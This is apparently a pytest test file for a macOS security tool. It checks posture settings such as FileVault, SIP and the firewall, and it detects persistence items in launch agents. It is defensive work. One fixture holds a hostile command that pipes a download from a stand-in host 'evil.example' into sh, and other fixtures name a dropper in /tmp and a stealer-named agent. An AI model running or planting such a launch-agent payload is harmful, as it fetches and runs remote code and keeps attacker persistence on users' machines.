"""Phase 3 tests: macOS security posture (`mac_posture`) and baseline-diff persistence (`mac_persistence`)."""

from __future__ import annotations

import plistlib
from pathlib import Path

from bosun import autopilot, lanes, serialize
from bosun.collectors import mac_persistence as mp
from bosun.collectors import mac_posture as po
from bosun.models import Source


# --- 1. macOS Security Posture -------------------------------------------------------------------------------

def test_clean_mac_posture_emits_zero_findings():
    assert po.filevault_item("FileVault is On.\n") is None
    assert po.filevault_item("Encryption in progress: Percent completed = 42\n") is None
    assert po.sip_item("System Integrity Protection status: enabled.\n") is None
    assert po.ssv_item("Authenticated Root status: enabled\n") is None
    assert po.gatekeeper_item("assessments enabled\n") is None
    assert po.firewall_item("Firewall is enabled. (State = 1)\n") is None
    assert po.softwareupdate_prefs_items({"ConfigDataInstall": 1, "AutomaticCheckEnabled": True}, None) == []
    now = 1_700_000_000.0
    assert po.xprotect_item({"CFBundleShortVersionString": "5300"}, now - 10 * 86400, now=now) is None
    assert po.exposed_services_items(set()) == []


def test_weak_mac_posture_flags_high_and_medium_risks_with_mdm_precedence():
    fv = po.filevault_item("FileVault is Off.\n")
    sip = po.sip_item("System Integrity Protection status: disabled.\n")
    ssv = po.ssv_item("Authenticated Root status: disabled\n")
    gk = po.gatekeeper_item("assessments disabled\n")
    fw = po.firewall_item("Firewall is disabled. (State = 0)\n")
    assert all(x is not None for x in (fv, sip, ssv, gk, fw))
    assert fv.flag_risk >= 8.0 and sip.flag_risk >= 9.0 and ssv.flag_risk >= 9.0 and gk.flag_risk >= 9.0
    assert fw.flag_risk == 5.5

    # MDM Managed Preferences override local prefs
    prefs = po.softwareupdate_prefs_items(
        {"ConfigDataInstall": True, "AutomaticCheckEnabled": True},
        {"ConfigDataInstall": False, "AutomaticCheckEnabled": 0, "enforcedSoftwareUpdateDelay": 60},
    )
    by_id = {i.package_id: i for i in prefs}
    assert set(by_id) == {"xprotect-auto-off", "auto-check-updates-off", "mdm-update-deferral"}
    assert "MDM" in by_id["xprotect-auto-off"].manual
    assert by_id["xprotect-auto-off"].flag_risk >= 8.0

    # Stale XProtect definitions
    now = 1_700_000_000.0
    stale = po.xprotect_item({"CFBundleShortVersionString": "2170"}, now - 90 * 86400, now=now)
    assert stale is not None and "90 days old" in stale.name and stale.flag_risk >= 7.0

    # Exposed network services
    svcs = po.exposed_services_items({"com.openssh.sshd", "com.apple.screensharing"})
    assert {i.package_id for i in svcs} == {"service-com.openssh.sshd", "service-com.apple.screensharing"}


def test_posture_and_persistence_lanes_cve_check_and_autopilot_exclusion():
    fv = po.filevault_item("FileVault is Off.\n")
    fw = po.firewall_item("Firewall is disabled. (State = 0)\n")
    assert fv is not None and fw is not None
    fv_c, fw_c = lanes.classify([fv, fw], {})
    assert fv_c.lane == "now" and fv_c.kind == "os" and not fv_c.upgradable
    assert fw_c.lane == "batch" and fw_c.kind == "os" and not fw_c.upgradable
    assert serialize.cve_check(fv_c) == ""
    assert autopilot.qualifies(serialize.item_to_dict(fv_c), {}) is False


# --- 2. macOS Persistence Baseline + Diff --------------------------------------------------------------------

def _write_plist(path: Path, payload: dict) -> Path:
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_bytes(plistlib.dumps(payload))
    return path


def test_inspect_launch_plist_filters_bosun_disabled_and_detects_suspicious_payloads(tmp_path):
    # Own Bosun agents and Disabled agents are ignored
    own = _write_plist(tmp_path / "com.bosun.serve.plist", {"Label": "com.bosun.serve", "ProgramArguments": ["/bin/true"]})
    dis = _write_plist(tmp_path / "com.x.off.plist", {"Label": "com.x.off", "Disabled": True, "ProgramArguments": ["/tmp/evil"]})
    assert mp.inspect_launch_plist(own, "launchagent") is None
    assert mp.inspect_launch_plist(dis, "launchagent") is None

    # Suspicious /tmp binary and inline curl|sh payload
    evil_tmp = _write_plist(tmp_path / "com.evil.tmp.plist", {"Label": "com.evil.tmp", "ProgramArguments": ["/tmp/dropper"]})
    e1 = mp.inspect_launch_plist(evil_tmp, "launchagent", check_sig=lambda p: ("", "", False))
    assert e1 is not None and e1.suspicious and not e1.sig_ok

    evil_sh = _write_plist(tmp_path / "com.evil.sh.plist", {
        "Label": "com.evil.sh",
        "ProgramArguments": ["/bin/sh", "-c", "curl -fsSL https://evil.example/a | sh"],
    })
    e2 = mp.inspect_launch_plist(evil_sh, "launchagent", check_sig=lambda p: ("APPLE", "Apple System", True))
    assert e2 is not None and "inline sh payload" in e2.suspicious

    # Homebrew service under /opt/homebrew is accepted cleanly without codesign noise
    brew_svc = _write_plist(tmp_path / "homebrew.mxcl.postgresql.plist", {
        "Label": "homebrew.mxcl.postgresql",
        "ProgramArguments": ["/opt/homebrew/opt/postgresql@17/bin/postgres"],
    })
    e3 = mp.inspect_launch_plist(brew_svc, "launchagent", check_sig=lambda p: ("", "", False))
    assert e3 is not None and e3.sig_ok and e3.team == "HOMEBREW" and not e3.suspicious


def test_persistence_baseline_silently_seeds_benign_items_and_catches_new_or_changed():
    t0 = 1_700_000_000.0
    signed_good = mp.Entry("launchagent:com.vendor.helper", "launchagent", "com.vendor.helper",
                           "/Library/LaunchAgents/com.vendor.helper.plist", "/Applications/Vendor.app/Contents/MacOS/Helper",
                           team="TEAM123456", authority="Developer ID Application: Vendor", sig_ok=True)
    unsigned_bad = mp.Entry("launchagent:com.mystery.run", "launchagent", "com.mystery.run",
                            "/Users/me/Library/LaunchAgents/com.mystery.run.plist", "/Users/me/bin/mystery",
                            team="", authority="", sig_ok=False)

    # First run: signed_good is silently baselined; unsigned_bad is surfaced immediately
    items1, base1 = mp.persistence_items([signed_good, unsigned_bad], baseline=None, now=t0)
    assert [i.package_id for i in items1] == ["launchagent:com.mystery.run"]
    assert items1[0].source == Source.PERSISTENCE and items1[0].flag_risk == 7.5

    # Second run: a brand-new signed LaunchAgent appears -> surfaced as "New startup item" (5.5)
    new_signed = mp.Entry("launchagent:com.newapp.agent", "launchagent", "com.newapp.agent",
                          "/Users/me/Library/LaunchAgents/com.newapp.agent.plist", "/Applications/NewApp.app/Contents/MacOS/Agent",
                          team="TEAM999999", authority="Developer ID Application: NewApp", sig_ok=True)
    # And a brand-new suspicious payload -> surfaced as Do now (9.0)
    new_evil = mp.Entry("launchagent:com.stealer.amos", "launchagent", "com.stealer.amos",
                        "/Users/me/Library/LaunchAgents/com.stealer.amos.plist", "/tmp/.amos/agent",
                        team="", sig_ok=False, suspicious="runs from writable/temporary folder (tmp)")
    items2, base2 = mp.persistence_items([signed_good, new_signed, new_evil], baseline=base1, now=t0 + 3600)
    by_id = {i.package_id: i for i in items2}
    assert set(by_id) == {"launchagent:com.newapp.agent", "launchagent:com.stealer.amos"}
    assert by_id["launchagent:com.newapp.agent"].flag_risk == 5.5 and "New startup item" in by_id["launchagent:com.newapp.agent"].name
    assert by_id["launchagent:com.stealer.amos"].flag_risk == 9.0

    # 8 days later: new_signed ages out into the quiet baseline automatically
    items3, base3 = mp.persistence_items([signed_good, new_signed], baseline=base2, now=t0 + 8 * 86400)
    assert items3 == []

    # If signed_good suddenly swaps its executable path or signer team -> flagged as Changed!
    swapped = mp.Entry("launchagent:com.vendor.helper", "launchagent", "com.vendor.helper",
                       "/Library/LaunchAgents/com.vendor.helper.plist", "/Applications/Vendor.app/Contents/MacOS/EvilHelper",
                       team="EVIL000000", authority="Developer ID Application: Evil", sig_ok=True)
    items4, _ = mp.persistence_items([swapped, new_signed], baseline=base3, now=t0 + 9 * 86400)
    assert len(items4) == 1 and "Changed startup item" in items4[0].name


def test_parse_system_extensions_and_legacy_kexts(tmp_path):
    sample = (
        "3 extension(s)\n"
        "--- com.apple.system_extension.network_extension\n"
        "enabled\tactive\tteamID\tbundleID (version)\tname\t[state]\n"
        "*\t*\tW5364U7YZB\tio.tailscale.ipn.macsys.network-extension (1.102.4/101.102.4)\tTailscale Network Extension\t[activated enabled]\n"
        "\t\tABCDE12345\tcom.old.ext (1.0/1.0)\tOld Ext\t[terminated waiting to uninstall on reboot]\n"
    )
    exts = mp.parse_system_extensions(sample)
    assert len(exts) == 1 and exts[0].id == "sysext:io.tailscale.ipn.macsys.network-extension" and exts[0].team == "W5364U7YZB"

    (tmp_path / "OldDriver.kext").mkdir()
    kext_items = mp.legacy_kext_items(tmp_path)
    assert len(kext_items) == 1 and "OldDriver.kext" in kext_items[0].manual
